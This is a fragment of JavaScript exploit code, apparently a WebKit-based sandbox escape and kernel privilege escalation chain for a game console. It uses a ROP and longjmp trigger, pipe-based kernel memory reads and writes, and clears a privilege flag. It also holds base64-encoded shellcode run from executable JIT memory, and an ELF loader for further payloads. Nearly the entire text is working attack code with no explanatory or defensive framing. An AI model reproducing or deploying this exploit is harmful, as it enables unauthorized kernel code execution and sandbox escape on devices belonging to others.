p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000000800000008n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12esc2RootVa);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 8); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12esc2RootPtr = p12fdReadQ(p12rtOut);
probePost('p12esc2-root', `va=0x${p12esc2RootVa.toString(16)}|ptr=0x${p12esc2RootPtr.toString(16)}|ok=${p12FdOk(p12esc2RootPtr) ? 1 : 0}|k1=${k1Count}`);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000000800000008n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12fdProc + 0x3e8n);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 8); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12esc2Dynlib = p12fdReadQ(p12rtOut);
probePost('p12esc2-proc', `proc=0x${p12fdProc.toString(16)}|dynlib=0x${p12esc2Dynlib.toString(16)}|ok=${p12FdOk(p12esc2Dynlib) ? 1 : 0}|k1=${k1Count}`);
if (p12FdOk(p12esc2RootPtr) && p12FdOk(p12esc2Dynlib)) {
stage_write64(stage_view, p12rtOut + 0x00, 0n); stage_write64(stage_view, p12rtOut + 0x08, 0xffffffffffffffffn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000000000000000n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12esc2Dynlib + 0xf0n);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(4, p12fdHitFd, stage.backing + p12rtOut, 0x10); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12esc2WrSc = stage_view.getUint32(RESULT_OFF, true);
probePost('p12esc2-wr-sc', `wr=0x${hex32(p12esc2WrSc)}|target=0x${(p12esc2Dynlib + 0xf0n).toString(16)}|k1=${k1Count}`);
stage_write64(stage_view, p12rtOut + 0x00, p12esc2RootPtr); stage_write64(stage_view, p12rtOut + 0x08, p12esc2RootPtr); stage_write64(stage_view, p12rtOut + 0x10, p12esc2RootPtr);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000000000000000n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12ourFd + 8n);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(4, p12fdHitFd, stage.backing + p12rtOut, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12esc2WrFd = stage_view.getUint32(RESULT_OFF, true);
probePost('p12esc2-wr-fd', `wr=0x${hex32(p12esc2WrFd)}|target=0x${(p12ourFd + 8n).toString(16)}|k1=${k1Count}`);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000001000000010n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12esc2Dynlib + 0xf0n);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x10); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12esc2Sc0 = p12fdReadQ(p12rtOut); p12esc2Sc1 = p12fdReadQ(p12rtOut + 8);
probePost('p12esc2-rd-sc', `scStart=0x${p12esc2Sc0.toString(16)}|scEnd=0x${p12esc2Sc1.toString(16)}|k1=${k1Count}`);
p12_frame(24, 0, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12esc2Uid = stage_view.getInt32(RESULT_OFF, true);
p12_frame(585, 0, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12esc2Isb = stage_view.getInt32(RESULT_OFF, true);
probePost('p12esc2-verify', `uid=0x${hex32(p12esc2Uid)}|is_in_sandbox=0x${hex32(p12esc2Isb)}|k1=${k1Count}`);
}
let p12JxRx = 0n, p12JxRw = 0n, p12JxRxNum = 0, p12JxRwNum = 0, p12JxWr = 0, p12JxRd = 0, p12JxEntry = 0, p12JxMem = 0n, p12JxPid = 0, p12JxRv659 = 0xffffffff, p12JxModN = 0;
let p12JxPipeRv = 0xffffffff, p12JxNewRfd = 0, p12JxNewWfd = 0, p12JxPipeOk = 0;
let p12ModI = 0, p12ModOff = 0, p12ModName = '', p12ModBase = 0n, p12ModText = 0n, p12ModHnd = 0;
let p12ModEhOk = 0, p12ModEhType = 0, p12ModEhPh = 0n, p12ModEhPhN = 0, p12ModEhMagic = [0, 0, 0], p12ModEhHdr = null, p12ModEhErr = '';
let p12LkMin = 0n, p12LkMax = 0n, p12LkI = 0;
let p12WebKitHnd = 0, p12WebKitBase = 0n, p12LibcHnd = 0, p12LkHnd = 0, p12LkBase = 0n, p12NetHnd = 0, p12NetBase = 0n;
let p12WebS1 = 0n, p12WebS1Sz = 0n, p12WebS2 = 0n, p12WebS2Sz = 0n, p12WebS3 = 0n, p12WebS3Sz = 0n, p12LibcS1 = 0n, p12LibcS1Sz = 0n, p12LibcS2 = 0n, p12LibcS2Sz = 0n, p12LibcS3 = 0n, p12LibcS3Sz = 0n, p12LkS1 = 0n, p12LkS1Sz = 0n, p12LkS2 = 0n, p12LkS2Sz = 0n, p12LkS3 = 0n, p12LkS3Sz = 0n, p12NetS1 = 0n, p12NetS1Sz = 0n, p12NetS2 = 0n, p12NetS2Sz = 0n, p12NetS3 = 0n, p12NetS3Sz = 0n, p12DynOut = '';
let p12SegPairs = [], p12SegI = 0, p12DynResI = 0, p12DynResOff = 0, p12DynScWr = 0, p12DynScRd = 0, p12DynScMarker = 0n;
let p12S604Rv = 0, p12S604Len = 0, p12S604DumpRv = 0, p12S604DumpLen = 0, p12S604I = 0, p12S604Str = '';
let p12DynListHead = 0n, p12DynPrimary = 0n, p12DynModRd = 0, p12DynNext = 0n, p12DynReadTarget = 0n;
let p12WalkVa = 0n, p12WalkIdx4 = 0, p12WalkIdx3 = 0, p12WalkIdx2 = 0, p12WalkIdx1 = 0, p12WalkE4 = 0n, p12WalkE3 = 0n, p12WalkE2 = 0n, p12WalkE1 = 0n, p12WalkPa3 = 0n, p12WalkPa2 = 0n, p12WalkPa1 = 0n, p12WalkPs2m = 0, p12WalkPhys = 0n, p12WalkPage = 0n, p12WalkTargetVa = 0n, p12WalkTIdx = 0, p12WalkTE = 0n, p12WalkTPhys = 0n, p12WalkTPage = 0n, p12WalkVal = 0n, p12PhI = 0, p12PhNum = 0, p12PhEnt = 0, p12PhOff = 0, p12PhType = 0, p12PhFlags = 0, p12PhBase = 0n, p12PhMeta = '', p12MemAddr = 0n, p12MemLen = 0, p12Mem = null, p12MemHex = '', p12MemStr = '', p12MemChar = 0;
let p12PrivOld = 0n, p12PrivWr = 0, p12PrivRw = 0, p12DlRv2001 = 0xffffffff, p12DlP2001 = 0n, p12DlRv1 = 0xffffffff, p12DlP1 = 0n, p12DlRv593 = 0xffffffff;
let p12DlsymName = '', p12DlsymRv = 0, p12DlsymOut = 0n;
let p12KreadAddr = 0n, p12KreadSize = 0, p12KreadChunk = 0, p12SymBuf = null, p12StrBuf = null, p12DumpI = 0, p12DumpJ = 0, p12Match = 0, p12MatchJ = 0, p12FindOffset = -1, p12SymCount = 0, p12SymIdx = 0, p12SymOff = 0, p12SymVal = 0n, p12SymType = 0, p12Nid = '', p12NidIdx = 0, p12Nids = [];
let p12ElfBin = '', p12ElfRaw = null, p12ElfRes = null, p12ElfWr = 0, p12ElfRd = 0, p12ElfPtr = 0n, p12ElfMagic = 0n, p12ElfExpect = 0n;
let p12LdJxCreate = 0, p12LdJxAlias = 0, p12LdRx = 0n, p12LdRw = 0n, p12LdRxNum = 0, p12LdRwNum = 0, p12LdPipeRv = 0, p12LdPipeRfd = 0, p12LdPipeWfd = 0, p12LdMaster = 0, p12LdVictim = 0, p12LdSetM = 0, p12LdSetV = 0;
let p12PrisonFlags = 0, p12PrisonNew = 0, p12PrisonWr = 0, p12PrisonRb = 0, p12PrisonSock6 = 0, p12PrisonSock4 = 0;
let p12RawStr = '';
let p12GetpidAddr = 0n, p12KdataBase = 0n;
let p12KpF = 0n, p12KpFiles = 0n, p12KpPipeObj = 0n, p12KpMasterObj = 0n, p12KpMasterCnt = 0, p12KpMasterPcb = 0n, p12KpMasterInp = 0n, p12KpVictimObj = 0n, p12KpVictimCnt = 0, p12KpVictimPcb = 0n, p12KpVictimInp = 0n, p12KpTmp = 0n, p12KpLen = 8, p12KpStep = 0, p12KpTarget = 0n, p12KpVal = 0n, p12KpWLen = 0, p12KpRb = 0n;
let p12Xhr = null, p12XhrStatus = 0, p12ElfCopyOff = 0, p12ElfCopyLen = 0, p12ElfChunk = 0, p12ElfWr2 = 0, p12ElfRd2 = 0, p12PayloadOut = 0, p12XhrChar = 0;
let p12LdRwx = 0n, p12LdRwxNum = 0, p12LdOv1 = 0, p12LdOv2 = 0, p12ElfBase = 0n, p12ElfDstNum = 0, p12ElfEntryNum = 0, p12OvrOk = 0, p12OvrPtr = 0n, p12OvrTclass = 0, p12ElfUseRwx = 0;
let p12SdkTestOk = 0, p12SdkTestVal = 0n, p12SdkTestTarget = 0n, p12SdkSetM = 0, p12SdkSetV = 0, p12RunPayload = 1, p12GetpidOff = 0;
let p12PatchMain = 0;
let p12PatchStopInit = 0;
let p12PatchStopKernel = 0;
let p12PatchStopSyscall = 0;
let p12CopyOutOk = 0, p12CopyOutRv = 0, p12CopyOutVal = 0n, p12CopyOutW1 = 0, p12CopyOutW2 = 0;
let p12CopyInOk = 0, p12CopyInRv = 0, p12CopyInVal = 0n, p12CopyInW1 = 0, p12CopyInW2 = 0, p12SdkObjMemRv = 0, p12SdkObjMemPtr = 0n, p12SdkMmapA = 0n, p12SdkMunmapRv = 0;
let p12CredOld = 0, p12CredNew = 0, p12CredRb = 0, p12CredSock6 = 0, p12CredSock6B = 0, p12CredSock4 = 0, p12CredSetM = 0, p12CredSetV = 0;
function p12RdU16(a, o) { return a[o] | (a[o + 1] << 8); }
function p12RdU32(a, o) { return (a[o] | (a[o + 1] << 8) | (a[o + 2] << 16) | (a[o + 3] << 24)) >>> 0; }
function p12RdU64(a, o) { let v = 0n; for (let i = 0; i < 8; i++) v |= BigInt(a[o + i]) << (8n * BigInt(i)); return v; }
function p12WrU64(a, o, v) { for (let i = 0; i < 8; i++) a[o + i] = Number((v >> (8n * BigInt(i))) & 0xffn); }
function p12BuildElfImage(raw, baseRx, imgSize) {
 const phoff = Number(p12RdU64(raw, 0x20)), shoff = Number(p12RdU64(raw, 0x28));
 const phentsize = p12RdU16(raw, 0x36), phnum = p12RdU16(raw, 0x38), shentsize = p12RdU16(raw, 0x3a), shnum = p12RdU16(raw, 0x3c);
 const entry = p12RdU64(raw, 0x18);
 let minVa = 0xffffffffffffffffn;
 for (let i = 0; i < phnum; i++) {
  const p = phoff + i * phentsize;
  if (p12RdU32(raw, p) !== 1) continue;
  const va = p12RdU64(raw, p + 16), mem = p12RdU64(raw, p + 40);
  if (mem !== 0n && va < minVa) minVa = va;
 }
 const minPage = minVa & ~0xfffn;
 const bias = baseRx - minPage;
 const img = new Uint8Array(imgSize || 0x4000);
 for (let i = 0; i < phnum; i++) {
  const p = phoff + i * phentsize;
  if (p12RdU32(raw, p) !== 1) continue;
  const off = Number(p12RdU64(raw, p + 8)), va = p12RdU64(raw, p + 16), fsz = Number(p12RdU64(raw, p + 32));
  if (fsz === 0) continue;
  const dst = Number(va - minPage);
  for (let j = 0; j < fsz; j++) img[dst + j] = raw[off + j];
 }
 for (let i = 0; i < shnum; i++) {
  const s = shoff + i * shentsize;
  if (p12RdU32(raw, s + 4) !== 4) continue;
  const off = Number(p12RdU64(raw, s + 24)), size = Number(p12RdU64(raw, s + 32));
  for (let j = 0; j + 24 <= size; j += 24) {
   const ro = p12RdU64(raw, off + j), ri = p12RdU64(raw, off + j + 8), ra = p12RdU64(raw, off + j + 16);
   if ((ri & 0xffffffffn) === 8n) p12WrU64(img, Number(ro - minPage), BigInt.asUintN(64, bias + ra));
  }
 }
 return { image: img, entry: Number(bias + entry), minPage: minPage, bias: bias };
}
const p12JxScOff = 0x13400;
const p12JxArgOff = 0x13500;
const p12JxSc = Array.from(atob('8w8e+lNBVEFVQVZBV0iD7DBIiTwkuBQAAAAPBUiLPCRIiUc4SLiId2ZVRDMiEUiJB0jHRygAAAAASItHEEiJRCQISItHIEiJRCQQSMdEJBgAAAAASMdEJCAAAAAASItEJCBIPQABAABzQEiLVCQQSMcCqAEAAInHMfa4YAIAAA8FSIXAdR1Ii0QkGEj/wEiJRCQYSIFEJBCoAQAASDtEJAhzB0j/RCQg67NIi1QkEEjHAqgBAAC/ASAAADH2uGACAAAPBUiFwHUWSItEJBhI/8BIiUQkGEiBRCQQqAEAAEiLPCRIi0QkGEiJRzAxwEiDxDBBX0FeQV1BXFvD'), (c) => c.charCodeAt(0));
for (let p12JxI = 0; p12JxI < 0x100; p12JxI++) stage_raw[p12JxScOff + p12JxI] = 0;
for (let p12JxI = 0; p12JxI < p12JxSc.length; p12JxI++) stage_raw[p12JxScOff + p12JxI] = p12JxSc[p12JxI];
for (let p12JxI = 0; p12JxI < 0x40; p12JxI++) stage_raw[p12JxArgOff + p12JxI] = 0;
stage_write64(stage_view, p12JxArgOff + 0x08, BigInt(stage.backing) + 0x14000n);
stage_write64(stage_view, p12JxArgOff + 0x10, 64n);
stage_write64(stage_view, p12JxArgOff + 0x18, BigInt(stage.backing) + 0x14100n);
stage_write64(stage_view, p12JxArgOff + 0x20, BigInt(stage.backing) + 0x15000n);
for (let p12JxI = 0; p12JxI < 0x100; p12JxI++) stage_raw[0x14000 + p12JxI] = 0;
stage_write64(stage_view, 0x14100, 0n);
stage_write64(stage_view, 0x13580, 0n);
p12_frame(687, stage.backing + 0x13580, 0, 0, 0, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12JxPipeRv = stage_view.getInt32(RESULT_OFF, true);
p12JxNewRfd = stage_view.getInt32(0x13580, true);
p12JxNewWfd = stage_view.getInt32(0x13584, true);
p12JxPipeOk = (p12JxPipeRv === 0 && p12JxNewRfd > 0 && p12JxNewWfd > 0) ? 1 : 0;
probePost('p12esc2-jitshm-pipe', `rv=0x${hex32(p12JxPipeRv)}|rfd=${p12JxNewRfd}|wfd=${p12JxNewWfd}|k1=${k1Count}`);
p12_frame(477, 0, 0x4000, 5, 1, p12JxCreate, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12JxRx = BigInt(stage_view.getUint32(RESULT_OFF, true)) | (BigInt(stage_view.getUint32(RESULT_OFF + 4, true)) << 32n);
p12JxRxNum = Number(p12JxRx & 0xffffffffffffn);
probePost('p12esc2-jitshm477-rx', `rx=0x${p12JxRx.toString(16)}|k1=${k1Count}`);
p12_frame(477, 0, 0x4000, 3, 1, p12JxAlias, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12JxRw = BigInt(stage_view.getUint32(RESULT_OFF, true)) | (BigInt(stage_view.getUint32(RESULT_OFF + 4, true)) << 32n);
probePost('p12esc2-jitshm477-rw', `rw=0x${p12JxRw.toString(16)}|k1=${k1Count}`);
p12JxRwNum = Number(p12JxRw & 0xffffffffffffn);
if (p12JxPipeOk) {
p12_frame(4, p12JxNewWfd, stage.backing + p12JxScOff, 0x100);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12JxWr = stage_view.getUint32(RESULT_OFF, true);
probePost('p12esc2-jitshm-wfdwr', `wr=0x${hex32(p12JxWr)}|off=0x${p12JxScOff.toString(16)}|k1=${k1Count}`);
p12_frame(3, p12JxNewRfd, p12JxRwNum, 0x100);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12JxRd = stage_view.getUint32(RESULT_OFF, true);
probePost('p12esc2-jitshm-copy', `rd=0x${hex32(p12JxRd)}|rw=0x${p12JxRw.toString(16)}|k1=${k1Count}`);
}
if (p12JxCreate >= 0 && p12JxAlias >= 0 && p12JxPipeOk && p12JxRx < 0x800000000000n && p12JxRw < 0x800000000000n && p12JxWr === 0x100 && p12JxRd === 0x100) {
p12JxEntry = p12JxRxNum;
triggerK1(stage.backing + p12JxArgOff, p12JxEntry);
p12JxMem = BigInt(stage_view.getUint32(p12JxArgOff, true)) | (BigInt(stage_view.getUint32(p12JxArgOff + 4, true)) << 32n);
p12JxRv659 = stage_view.getUint32(p12JxArgOff + 0x28, true);
p12JxModN = stage_view.getUint32(p12JxArgOff + 0x30, true);
p12JxPid = stage_view.getUint32(p12JxArgOff + 0x38, true);
}
probePost('p12esc2-jitshm-exec', `entry=0x${p12JxEntry.toString(16)}|mem=0x${p12JxMem.toString(16)}|ok=${p12JxMem === 0x1122334455667788n ? 1 : 0}|pid=0x${hex32(p12JxPid)}|rv659=0x${hex32(p12JxRv659)}|n=${p12JxModN}|k1=${k1Count}`);
for (p12ModI = 0; p12ModI < p12JxModN; p12ModI++) {
p12ModOff = 0x15000 + p12ModI * 0x1a8;
p12ModName = p12rtCStr(p12ModOff + 8, 40);
p12ModBase = p12fdReadQ(p12ModOff + 0x110);
p12ModText = p12fdReadQ(p12ModOff + 0x118);
p12ModHnd = stage_view.getUint32(p12ModOff + 0x108, true);
probePost('p12esc2-mod' + p12ModI, `h=0x${hex32(p12ModHnd)}|name=${p12ModName}|base=0x${p12ModBase.toString(16)}|text=0x${p12ModText.toString(16)}|init=0x${p12fdReadQ(p12ModOff + 0x148).toString(16)}|fini=0x${p12fdReadQ(p12ModOff + 0x150).toString(16)}|eh=0x${p12fdReadQ(p12ModOff + 0x158).toString(16)}|s0v=0x${p12fdReadQ(p12ModOff + 0x160).toString(16)}|s0sz=0x${hex32(stage_view.getUint32(p12ModOff + 0x168, true))}|s0p=0x${hex32(stage_view.getUint32(p12ModOff + 0x16c, true))}|s1v=0x${p12fdReadQ(p12ModOff + 0x170).toString(16)}|s1sz=0x${hex32(stage_view.getUint32(p12ModOff + 0x178, true))}|s1p=0x${hex32(stage_view.getUint32(p12ModOff + 0x17c, true))}|cnt=0x${hex32(stage_view.getUint32(p12ModOff + 0x1a0, true))}|fl=0x${hex32(stage_view.getUint32(p12ModOff + 0x1a4, true))}|k1=${k1Count}`);
if (p12ModName.includes('libSceNKWebKit.sprx')) { p12WebKitHnd = p12ModHnd; p12WebKitBase = p12ModBase; }
if (p12ModName.includes('libSceLibcInternal')) p12LibcHnd = p12ModHnd;
if (p12ModName.includes('libkernel_web')) { p12LkHnd = p12ModHnd; p12LkBase = p12ModBase; }
if (p12ModName.includes('libSceNet.sprx')) { p12NetHnd = p12ModHnd; p12NetBase = p12ModBase; }
}
if (targets && targets.lkEntries && targets.lkEntries.length) {
p12LkMin = targets.lkEntries[0].value;
p12LkMax = targets.lkEntries[0].value;
for (p12LkI = 1; p12LkI < targets.lkEntries.length; p12LkI++) {
if (targets.lkEntries[p12LkI].value < p12LkMin) p12LkMin = targets.lkEntries[p12LkI].value;
if (targets.lkEntries[p12LkI].value > p12LkMax) p12LkMax = targets.lkEntries[p12LkI].value;
}
probePost('p12esc2-lkrange', `n=${targets.lkEntries.length}|min=0x${p12LkMin.toString(16)}|max=0x${p12LkMax.toString(16)}|span=0x${(p12LkMax - p12LkMin).toString(16)}|k1=${k1Count}`);
}
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000000800000008n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12esc2Dynlib + 0x140n);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 8); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12PrivOld = p12fdReadQ(p12rtOut);
probePost('p12esc2-priv-old', `flags=0x${p12PrivOld.toString(16)}|k1=${k1Count}`);
stage_write64(stage_view, p12rtOut, p12PrivOld & 0xfffffffffffffffen);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000000000000000n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12esc2Dynlib + 0x140n);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(4, p12fdHitFd, stage.backing + p12rtOut, 8); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12PrivWr = stage_view.getUint32(RESULT_OFF, true);
probePost('p12esc2-priv-wr', `wr=0x${hex32(p12PrivWr)}|target=0x${(p12esc2Dynlib + 0x140n).toString(16)}|k1=${k1Count}`);
stage_write64(stage_view, 0x19000, 0x160n);
p12_frame(593, p12WebKitHnd, stage.backing + 0x19000, 0, 0, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12DlRv593 = stage_view.getUint32(RESULT_OFF, true);
p12WebS1 = p12fdReadQ(0x19000 + 0x118); p12WebS1Sz = BigInt(stage_view.getUint32(0x19000 + 0x120, true));
p12WebS2 = p12fdReadQ(0x19000 + 0x128); p12WebS2Sz = BigInt(stage_view.getUint32(0x19000 + 0x130, true));
p12WebS3 = p12fdReadQ(0x19000 + 0x138); p12WebS3Sz = BigInt(stage_view.getUint32(0x19000 + 0x140, true));
